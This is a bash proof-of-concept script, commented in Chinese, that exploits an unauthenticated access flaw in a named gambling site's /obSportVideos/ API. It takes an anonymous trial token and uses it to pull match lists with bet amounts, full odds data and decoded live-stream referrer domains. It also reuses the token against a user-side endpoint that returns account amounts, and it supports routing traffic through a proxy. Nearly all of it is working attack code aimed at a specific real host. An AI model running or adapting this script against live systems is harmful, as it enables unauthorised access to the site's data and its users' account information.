#!/usr/bin/env bash
# lw236 系博彩站 /obSportVideos/yewu{N}/ 未授权体育数据读取
# 用法: HOST=1041.lw236.com [PROXY=http://1.2.3.4:8080] bash lw236_obsportvideos_yewu_unauth.sh
set -u
HOST=${HOST:?set HOST}
[ -n "${PROXY:-}" ] && export https_proxy=$PROXY http_proxy=$PROXY
CTX=${CTX:-yewu11}      # yewu11=JOB 业务面, yewu12=USER 用户面
BASE="https://$HOST/obSportVideos/$CTX"
OUT=${OUT:-/tmp/lw236_out}; mkdir -p "$OUT"

echo "[*] step1 匿名取试玩 token"
LOGIN=$(curl -s -X POST "https://$HOST/api/game/obTryLogin" -H 'Content-Type: application/json' -d '{}')
echo "$LOGIN" | head -c 400; echo
TOKEN=$(echo "$LOGIN" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("token",""))')
[ -z "$TOKEN" ] && { echo "[-] no token, abort"; exit 1; }
H="requestId: $TOKEN"

echo "[*] step2 阴性对照（不带头 / 假 token）"
curl -s "$BASE/v1/w/getVideos" | head -c 200; echo
curl -s -H 'requestId: deadbeefdeadbeef' "$BASE/v1/w/getVideos" | head -c 200; echo

echo "[*] step3 正例：全站赛事列表"
curl -s -H "$H" "$BASE/v1/w/getVideos" -o "$OUT/getVideos.json" -w 'HTTP %{http_code} %{size_download}B\n'
python3 - "$OUT/getVideos.json" <<'PY'
import sys,json
d=json.load(open(sys.argv[1]))
print("code=",d.get("code"),"count=",len(d.get("data") or []))
for m in (d.get("data") or [])[:5]:
    print(" mid=",m.get("mid"),"tn=",m.get("tn"),"betAmount=",m.get("betAmount"))
PY

echo "[*] step4 单场全量赔率/投注量"
MID=$(python3 -c 'import json,sys;print((json.load(open(sys.argv[1])).get("data") or [{}])[0].get("mid",""))' "$OUT/getVideos.json")
echo "MID=$MID"
curl -s -H "$H" "$BASE/v1/w/matchDetail/getMatchOddsInfo1?mid=$MID" -o "$OUT/odds.json" -w 'HTTP %{http_code} %{size_download}B\n'

echo "[*] step5 直播 refer 域名（gzip+base64）"
curl -s -H "$H" -H 'Content-Type: application/json' -X POST "$BASE/v1/w/liveVideoUrlPB" -d "{\"mid\":$MID,\"device\":\"PC\"}" -o "$OUT/live.json"
python3 - "$OUT/live.json" <<'PY'
import sys,json,base64,gzip
b=json.load(open(sys.argv[1]))["data"]
print(gzip.decompress(base64.b64decode(b)).decode()[:300])
PY

echo "[*] step6 跨 context：同一 token 打 yewu12"
curl -s -H "$H" "https://$HOST/obSportVideos/yewu12/user/amount" | head -c 300; echo